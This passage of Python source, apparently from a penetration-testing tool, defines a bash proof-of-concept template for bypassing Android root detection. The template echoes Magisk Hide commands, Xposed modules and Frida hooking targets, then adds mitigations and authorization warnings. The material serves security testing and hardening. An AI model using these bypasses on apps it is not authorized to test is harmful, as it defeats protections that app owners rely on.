        echo "Command: logcat | grep -i 'root\\|superuser\\|su'"
        echo "Look for messages indicating root detection attempts"

        # Test app behavior with different root states
        echo "\\n3.3 Test app behavior"
        echo "1. Run app normally (root visible)"
        echo "2. Run app with root hidden"
        echo "3. Compare behavior differences"

    else
        echo "No specific package specified for testing"
        echo "General root detection testing steps:"
        echo "1. Identify target application"
        echo "2. Run with root enabled"
        echo "3. Apply bypass techniques"
        echo "4. Run again and compare behavior"
    fi
}

# Function to demonstrate advanced bypass methods
demonstrate_advanced_bypass() {
    echo "\\n4. Advanced Bypass Methods"

    echo "\\n4.1 Magisk Hide"
    echo "Description: Use Magisk Hide to hide root from specific apps"
    echo "Command: magisk --hide $PACKAGE_NAME"
    echo "This systemlessly hides root from the target application"

    echo "\\n4.2 Xposed Framework Modules"
    echo "Description: Use Xposed modules to hook and modify detection methods"
    echo "Modules: RootCloak, Hide My Root"
    echo "These modules hook Java methods to return false for root checks"

    echo "\\n4.3 Custom Hooking"
    echo "Description: Use Frida or similar to hook detection methods"
    echo "Target methods:"
    echo "  - File.exists() calls for su binary"
    echo "  - Runtime.exec() calls for su commands"
    echo "  - Native function calls that check root"

    echo "\\n4.4 Virtual Environment"
    echo "Description: Run app in non-rooted virtual environment"
    echo "Tools: Android Virtual Device, Genymotion"
    echo "Limitation: May not work for apps requiring hardware features"
}

# Function to provide recommendations
provide_recommendations() {
    echo "\\n=== Security Recommendations ==="
    echo "For Application Developers:"
    echo "1. Implement multiple layers of root detection"
    echo "2. Use server-side validation for critical operations"
    echo "3. Detect common bypass tools (Magisk, Xposed)"
    echo "4. Implement anti-hooking measures"
    echo "5. Use certificate pinning and code obfuscation"
    echo ""
    echo "For Security Testers:"
    echo "1. Test all bypass techniques systematically"
    echo "2. Document which methods work for each app"
    echo "3. Test on both rooted and non-rooted devices"
    echo "4. Verify that sensitive operations are properly protected"
    echo "5. Check for client-side security bypass possibilities"
}

# Main execution
main() {
    echo "Starting Root Detection Bypass POC..."
    echo "Timestamp: $(date)"

    check_root_status
    demonstrate_bypass_techniques
    test_app_root_detection
    demonstrate_advanced_bypass
    provide_recommendations

    echo "\\n=== POC Completed ==="
    echo "Remember: Only use these techniques for authorized testing!"
}

# Run the POC
main
""",
            description="Demonstrates techniques to bypass root detection in mobile applications",
            requirements=[
                "Android device with ADB access",
                "Root access (for full testing)",
                "Magisk (optional)",
            ],
            warnings=[
                "Only test on devices you own or have permission to test",
                "Requires Android device with root access for full demonstration",
                "Some techniques may void device warranty",
            ],
            mitigations=[
                "Implement multiple layers of root detection",
                "Use server-side validation for critical operations",
                "Detect common bypass tools and frameworks",
                "Implement anti-hooking and anti-debugging measures",
            ],
        )

        self._templates[(VulnerabilityType.ROOT_DETECTION_BYPASS, "bash")] = [root_bypass_template]
